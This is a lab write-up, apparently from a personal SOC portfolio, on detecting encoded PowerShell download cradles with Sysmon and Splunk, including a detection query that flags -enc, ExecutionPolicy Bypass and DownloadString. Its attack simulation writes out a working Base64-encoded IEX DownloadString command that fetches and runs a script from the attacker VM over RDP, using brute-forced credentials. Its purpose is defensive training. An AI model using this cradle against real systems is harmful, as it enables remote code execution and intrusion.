# Suspicious Powershell Detection

<br>

| Category | Details |
| :--- | :--- |
| **MITRE ATT&CK** | [T1059.001: Command and Scripting Interpreter, PowerShell](https://attack.mitre.org/techniques/T1059/001/) & [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| **Tactic** | Execution |
| **Attacker** | Kali Linux VM (`192.168.20.12`) |
| **Target** | Windows 10 VM (`192.168.20.13`) |
| **Log Source** | Sysmon, `index=sysmon` |
| **Main Events** | ID 1 (Process Creation), ID 3 (Network Connection) |

<br><br>

## Summary
From initial brute force attack, used the RDP access to run a Base64-encoded PowerShell command which downloaded a script from the Kali Linux VM and executed it in the Windows 10 VM. Splunk was then used to detect the suspicious activity using sysmon process creation logs.
* Attackers encode PowerShell commands to prevent immediately noticing malicious activity, and use `DownloadString()` to be able to use more tools without saving a file to disk (A "download cradle")
**This attack continues from the brute force detection**: (Assuming that the same brute force attack is done to local account **`trant`**) It uses the exploited Windows 10 VM credentials from a brute force attack to be able to run suspicious powershell scripts on it, which displays a realistic attack chain

<br><br>

## Before Running...
* **Ensure Sysmon is running** (`index=sysmon`, check [Project Setup](../setup.md), Part 5)
    * In PowerShell:
 ```bash
        Get-Service Sysmon64
```
* **Confirm Sysmon is sending log data to Splunk**, (check [Project Setup](../setup.md), Add-ons/Splunk Universal Forwarder)
* **Confirm a working RDP session** to the Windows VM using the account cracked in the brute force detection

<br><br>

## Attack Simulation

### Set up the "Malicious" Script:
* This lab will only collect harmless system information and serve it over a local server using this script in the Kali Linux Command Prompt:
```bash
mkdir -p ~/web && cd ~/web
cat > update.ps1 << 'EOF'
whoami
hostname
ipconfig
"Lab test: script ran" | Out-File "$env:TEMP\lab-test.txt"
EOF
python3 -m http.server 8080
```
* This creates a web server running on the Kali Linux VM so that the Windows VM can download the file, which is realistic to how a real attacker would host a payload 

| Script | What it does |
| :--- | :--- |
| `mkdir -p ~/web && cd ~/web` | Creates 'web' directory inside the home folder.`-p` is to prevent any errors if the directory already exists/needs parent folders. `cd ~/web moves shell to the same root directory as the web server so they have the same root. `cd ~/web` only works if the script before `&&` works first  |
| `cat > update.ps1 >> 'EOF'` | opens file named '`update.ps1`' to be written in, and `<< 'EOF'` starts the document from **there**, which everything that's written from then on is inputted into `update.ps1` until a line contain 'EOF' is typed. |
| `whoami` | Prints the current user account on Windows executable programs |
| `hostname` | Prints the host machine's computer name on Windows executable programs|
| `ipconfig` | Prints machine's network details (IPs, subnets, gateways) on Windows executable programs |
| `"Lab test: script ran" \| Out-File "$env:TEMP\lab-test.txt"` | Saves a `.txt` file in Window's temproary folders, and writes "`Lab test: script ran`". `Out-File` is a PowerShell command saves the string into the `.txt` file. `$env:TEMP\lab-test.txt` shortcut that creates the destination path (to the users' temp folder) |
| `EOF` | Closes the `.txt` file which finishes writing inside `updates.ps1` |
| `python3 -m http.server 8080` | Launches a Python built-in server on TCP port 8080 to serve files over | 
* This creates a web server running on the Kali Linux VM so that the Windows VM can download the file, which is realistic to how a real attacker would host a payload
<br>

**Results:**

![Creating 'Malicious' Script](../images/make-powershell-script.png)
* Keep this terminal open to have the web server running

<br><br>

### Encode the Command:
 Encode the command that will be run on the victim machine to somewhat disguise the command from first glance like a real attacker:
```bash
echo -n "IEX (New-Object Net.WebClient).DownloadString('http://192.168.20.12:8080/update.ps1')" | iconv -t UTF-16LE | base64 -w 0; echo
```
| Script | What it does |
| :--- | :--- |
| `IEX (New-Object Net.WebClient)` | "Invoke-Expression"; runs whatever text comes back from the download. `New-Object Net.WebClient` creates a .NET object which can make HTTP requests. |
| `DownloadString('http://192.168.20.12:8080/update.ps1')` | Pulls the script (`updates.ps1`) over HTTP from the web server without without having to save it to disk |
| `iconv -t UTF-16LE` \| `base64 -w 0` | Encodes the command with UTF-16LE, then to Base64 (to turn into ASCII text). `-w 0` disables line wrapping to make the encoded text one unbroken string |

<br>

**Results**:

![Encoding 'Malicious' Command](../images/make-script-string.png)
* There should be a long string output, which is the UTF16LE/base64 encoded command to run the script (`updates.ps1`)

<br><br>

### RDP into the Victim Machine:

* Use the exploited credentials to RDP into the machine in Kali Linux Command Prompt:
```
xfreerdp3 /v:<Victim_IP> /u:<Victim Account Name> /cert:ignore +clipboard
```
| Script | What it does |
| :--- | :--- |
|  `xfreerdp3` | RDP executable |
| `/v:<Victim_IP>` | Defines the target machine's IP address for the RDP session |
| `/u:<Victim Account  Name>` | Defines target's account name |
| `/cert:ignore ` | Accepts SSL/TLS security certificate so it doesn't prompt for verification |
| `+clipboard` | Allows for copy and paste text/files from one machine to the other |

<br>

**Results:**

![RDP Command Prompt](../images/remote-desktop-to-w10vm.png)
* Press `Enter` when prompts for `Domain:` (Not within a Domain), and for `Password:` input the user's exploited password credential (from brute force attack).
* Opens a **remote window** with the Windows 10 VM's UI:
![Remote Window](../images/rdp-window10-open.png)

<br><br>

### Open Command Prompt on Remote Window:
Open Command Prompt on the remote window Windows 10 UI, and run the script:
```
powershell.exe -NoProfile -ExecutionPolicy Bypass -NoExit -EncodedCommand <Encoded Base64 String>
```

| Script | What it does |
| :--- | :--- |
|  `powershell.exe` | Starts powershell executable within Command Prompt|
| `-NoProfile | Faster and less alerting way to run an executable since it doesn't load regular PowerShell profile scripts and settings |
| `ExecutionPolicy Bypass` | Bypasses PowerShell's execution policy **only for this one script** (Does **not** turn the policy off) |
| `-EncodedCommand` | In order to run the Base64 encoded command instead of running the normal plain text command
* Should run the `updates.ps1` script, which would output the account username, the computer's name, and network information (IPs, subnets, gateways) of the victim's machine.

<br>

**Results:**
![Remote Window Command Prompt Executable](../images/cmdline-final-attack.png)
* Displays the computer name: `DESKTOP-JME75AT`     
* Displays Account Username: `test`
* Displays Network Configuration:
    * IPv6 Address: `fe80::23d:be12:f89f:4a47%4`
    * IPv4 Address: `192.168.20.13`
    * Subnet Mask: `255.255.255.0`
    * Default Gateway: `None`

<br><br>

## Detection ✅🔍
* Time Range Picker in all of these Splunk Searches are set to **In the past 15 minutes**

### In Splunk, see if any PowerShell actions have been done:
```
index=sysmon EventCode=1 Image="*\\powershell.exe"
| table _time, User, ParentImage, CommandLine
```
| Line | What it does |
| :--- | :--- |
| `index=sysmon EventCode=1` | Filters search for only **process creation events** from Sysmon |
| `Image="*\\powershell.exe"` | Makes sure the filepath ends with `"\powershell.exe"` (only PowerShell processes) |
| `table _time, User, ParentImage, CommandLine` | Displays time of event, who ran it, what launched it (filepath), and the full command |

<br>

**Results:**

![First Suspicious PowerShell Search](../images/powershell-spl-search1.png)
* The very top row shows the attack event, since the `ParentImage` came from `cmd.exe`, where the attack command took place. It also has a real user `trant` as its `User`, which indicates a real person carried out the action
* The other two indicate **Windows Background Processes**, as the user is `NT AUTHORITY\SYSTEM` which is what Windows uses for its own tasks/processes. These two events also take place about 4 minutes before the actual attack event.

<br><br>

### Now, detect the actual **Suspicious** PowerShell Executions in Splunk:
```
index=sysmon EventCode=1 Image="*\\powershell.exe" (CommandLine="* -enc*" OR CommandLine="*ExecutionPolicy Bypass*" OR CommandLine="*DownloadString*") | table _time, User, ParentImage, CommandLine
```
| Line | What it does |
| :--- | :--- |
| `(CommandLine="* -enc*" OR CommandLine="*ExecutionPolicy Bypass*" OR CommandLine="*DownloadString*")` | `CommandLine="* -enc*"` searches for base64-encoded commands which attackers would normally do. `CommandLine="*ExecutionPolicy Bypass*"` checks for commands that are meant to bypass Windows Security policies `CommandLine="*DownloadString*"` is meant to filter for fileless downloads (.NET method meant fetch code from the web server to run it directly to RAM)|

<br>

**Results:**

![Second Suspicious PowerShell Search](../images/powershell-spl-search2.png)
* Only one row comes out with the **actual attack event**
* Very similar output to the last search
* Shows the **full encoded string of the attack**

<br><br>

## Investigation

### Decode the Base64-Encoded String:
* Decode the string since it is an obvious encoded string within the command using **PowerShell**:
```bash
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('<Encoded String>'))
```
* **Decodes a Base64-Encoded UTF-16LE String into original readable command**

<br>

**Results:**

![Decode the Base64-Encoded String](../images/string-decode.png)
* Confirms the command downloads `updates.ps1` from the attacker's IP address (`192.168.20.12`) and runs it

<br><br>

### Try to find if PowerShell made any network connections within the attack's timeframe:
```
index=sysmon EventCode=3 Image="*\\powershell.exe" | table _time, DestinationIp, DestinationPort
```
| Line | What it does |
| :--- | :--- |
| `index=sysmon EventCode=3` | Filters search for **network connection events** from Sysmon |
| `table _time, DestinationIp, DestinationPort` | Creates a table to show events' time of occurrence, the IP address the connection was made to, and a remote port that was used for the network connection | 

<br>

**Results:**

![Third Suspicious PowerShell Search](../images/powershell-spl-search3.png)
* Displays exact time the connection through PowerShell was made (`2026-12-24 00:23:53:527`)
* Displays the IP address the connection was made to: `192.168.20.12` (Kali Linux VM IP)
* Displays the remote port that was used for the connection: Port `8080`

<br><br>

### Finally, check what programs PowerShell actually run within that command:
```
index=sysmon EventCode=1 ParentImage="*\\powershell.exe" | table _time, Image, CommandLine
```
| Line | What it does |
| :--- | :--- |
| `index=sysmon EventCode=1` | Filters search for **process creation events** from Sysmon |
| `ParentImage="*\\powershell.exe"` | Filters search to programs that were launched from PowerShell |
| `table _time, Image, CommandLine` | Displays table with columns of time of event occurrence, the program's executable filepath, and the actual string command | 

<br>

**Results:**

![Fourth Suspicious PowerShell Search](../images/powershell-spl-search4.png)
* This shows the commands executed that were written in `updates.ps1`:
    * `ipconfig.exe`
    * `HOSTNAME.EXE`
    * `whoami.exe`
* These also were at almost exactly the same time as the network connection (Sysmon Event 3) to the attacker IP at port `8080` from 

<br><br>

## Analyst Assessment:
* **Who:** User `trant`
* **What happened:** An encoded PowerShell command that was fetched from a remote session which was downloaded/ran a script from another host. This script ran follow-on processes to gain basic system information
* **When:** `2026-12-24 05:23:53` UTC
* **Severity:** High: This is not just reconnaissance or a failed attempt that was detected, as it was actual code execution with a remote session from an external malicious host (A more damaging chain of commands are possible)
* **Verdict:** True positive: since attack was simulated for project purposes

<br><br>

## Next Steps
* Isolate the host since commands were ran (can prevent lateral movement or any further damage outside of the account)
* Disable Credentials to make sure no one (including the actual host) can get in
* Block the Attacker IP, and harden configuration that allows this connection to occur (such as RDP)
* Find and preserve any downloaded scripts/files from the attacker (`$env:TEMP\lab-test.txt` in this lab)
* Search for lateral movement from the attacker, and eradicate any access from the attacker
* Tune the search better for shortened flags, and make it more advanced for behavioral activity rather than dependening on flag names

<br><br>

## Limitations/False Positives
* **Some Flags are used by authorized actors**
    * Flags like `-ExecutionPolicy Bypass` is common for deployments by Admins, which can be negligible for real searches
* **Rewording/Shortening Flags**
    * Some flags such as `-EncodedCommand` (`-e`, `-en`, `-enc`) can be shortened, and `DownloadString()` can be written in other ways with different .NET download methods. This means that searches require more tuning to account for these variants.
* **Sysmon Configuration Limitation**
    * A different config for Sysmon (other than SwiftOnSecurity) can result in different outputs for events (missing or over-recording events)
* **Different variations of `powershell.exe`**
    * Renamed binaries can evade these searches. Newer "`pwsh.exe`" is also not accounted for in searches (Powershell 6-7)

<br><br>

## Lessons Learned
* **Encoded commands are not encrypted commands**; Encoded commands are reversible with public algorithms, and aren't used for preventing unauthorized access to its contents
* **Sysmon Event 1** searches paired with **Sysmon Event 3** searches showcases a **more complete idea** of what attack occured, and how it did
* Sysmon's `ParentImage` field is useful for finding unconventional chains of processes; such as opening `powershell.exe` on `cmd.exe` instead of opening it straight from the UI.
* **Searches need to be more detailed and well tuned for real attacks** as these searches only consider the lab's environment/circumstances (names of flags in searches)
    * Same can go to different attack methods as real enterprise SOCs should be able to detect increasingly complex/stealthy attacks
* **Adding this to the attack chain** (built on the brute force attack) is more convincing than separate individual detections.






